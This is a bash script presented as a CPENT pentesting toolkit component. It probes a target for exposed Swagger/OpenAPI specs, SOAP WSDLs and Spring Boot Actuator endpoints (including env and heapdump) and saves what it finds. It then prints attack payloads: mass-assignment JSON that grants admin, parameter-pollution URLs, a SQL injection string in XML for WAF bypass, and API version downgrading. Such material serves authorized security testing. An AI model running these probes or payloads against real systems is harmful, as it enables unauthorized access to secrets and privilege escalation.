#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - REST, OpenAPI, Swagger & SOAP API Security Auditor
#
# Usage:
#   ./api_security_audit.sh <TARGET_URL> [OUTPUT_DIR]
#
# Examples:
#   ./api_security_audit.sh "http://10.10.10.10"
#   ./api_security_audit.sh "http://10.10.10.10:8080" ./api_out
#
# Authorized lab/assessment environments only.
# ============================================================

set -u

TARGET_URL="${1:-}"
OUT="${2:-/tmp/api_audit_$(date +%s)}"

if [[ -z "$TARGET_URL" ]]; then
    echo "Usage: $0 <TARGET_URL> [OUTPUT_DIR]"
    echo "  Example: $0 'http://10.10.10.10'"
    exit 1
fi

mkdir -p "$OUT"

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
RED='\033[0;31m'; BLUE='\033[0;34m'; NC='\033[0m'

ok()   { echo -e "${GREEN}[+]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
info() { echo -e "${BLUE}[*]${NC} $1"; }
hit()  { echo -e "${RED}[!!!]${NC} $1"; }
label(){ echo -e "\n${CYAN}━━━ $1 ━━━${NC}"; }

BASE_URL="${TARGET_URL%/}"

echo -e "${CYAN}"
echo "╔══════════════════════════════════════════════════════════╗"
echo "║          API SECURITY AUDITOR & DOCS EXTRACTOR          ║"
echo "║       REST | Swagger / OpenAPI | SOAP WSDL | Actuator   ║"
echo "╚══════════════════════════════════════════════════════════╝"
echo -e "${NC}"
echo "Target  : $BASE_URL"
echo "Output  : $OUT"
echo

# ─────────────────────────────────────────────
# 1. API Documentation & Schema Discovery
# ─────────────────────────────────────────────
label "1. API SPECIFICATION & DOCUMENTATION DISCOVERY"

DOC_PATHS=(
    "/swagger.json"
    "/swagger/v1/swagger.json"
    "/v2/api-docs"
    "/v3/api-docs"
    "/openapi.json"
    "/openapi.yaml"
    "/api-docs"
    "/swagger-ui.html"
    "/swagger-ui/index.html"
    "/swagger/index.html"
    "/docs"
    "/api/docs"
    "/redoc"
    "/api.json"
    "/api/v1/spec"
    # SOAP WSDL
    "/ws?wsdl"
    "/service.asmx?wsdl"
    "/api.asmx?wsdl"
    "/soap?wsdl"
    # Spring Boot Actuators
    "/actuator"
    "/actuator/env"
    "/actuator/beans"
    "/actuator/mappings"
    "/actuator/heapdump"
)

FOUND_SPECS=()

info "Probing $((${#DOC_PATHS[@]})) standard API definition & actuator endpoints..."

for p in "${DOC_PATHS[@]}"; do
    URL="${BASE_URL}${p}"
    CODE=$(curl -sk -o /dev/null -w "%{http_code}" --max-time 5 "$URL" 2>/dev/null)
    if [[ "$CODE" =~ ^(200|301|302)$ ]]; then
        hit "FOUND API ASSET: $URL (HTTP $CODE)"
        FOUND_SPECS+=("$URL")
        curl -sk --max-time 10 "$URL" > "$OUT/spec_$(echo "$p" | tr '/?&=' '____').txt" 2>/dev/null
    fi
done

if [[ ${#FOUND_SPECS[@]} -gt 0 ]]; then
    ok "Discovered ${#FOUND_SPECS[@]} accessible API documentation/spec files."
else
    info "No public OpenAPI/Swagger/WSDL definition files found."
fi
echo

# ─────────────────────────────────────────────
# 2. HTTP Parameter Pollution (HPP) & Mass Assignment
# ─────────────────────────────────────────────
label "2. API MASS ASSIGNMENT & PARAMETER POLLUTION GUIDE"

cat << 'APIGUIDE'
  [1] Mass Assignment (Elevate Role / Inject Admin Properties):
    # When creating/updating user profile via JSON, inject privileged attributes:
    POST /api/v1/user/update HTTP/1.1
    {
      "name": "hacker",
      "email": "hacker@domain.com",
      "role": "admin",
      "isAdmin": true,
      "is_superuser": 1,
      "verified": true
    }

  [2] HTTP Parameter Pollution (HPP):
    # Bypass authorization by splitting or duplicating parameters:
    GET /api/transfer?from=100&to=200&amount=10&amount=1000
    GET /api/user?id=123&id=1

  [3] Content-Type / XML / JSON Injection Switching:
    # If JSON is protected by WAF, try converting payload to XML:
    Content-Type: application/xml
    <user><id>1' OR 1=1--</id></user>

  [4] API Version Downgrading:
    # Older API versions often lack modern authentication/validation checks:
    /api/v3/users -> /api/v1/users (often unauthenticated)
APIGUIDE

echo
ok "API security audit completed."
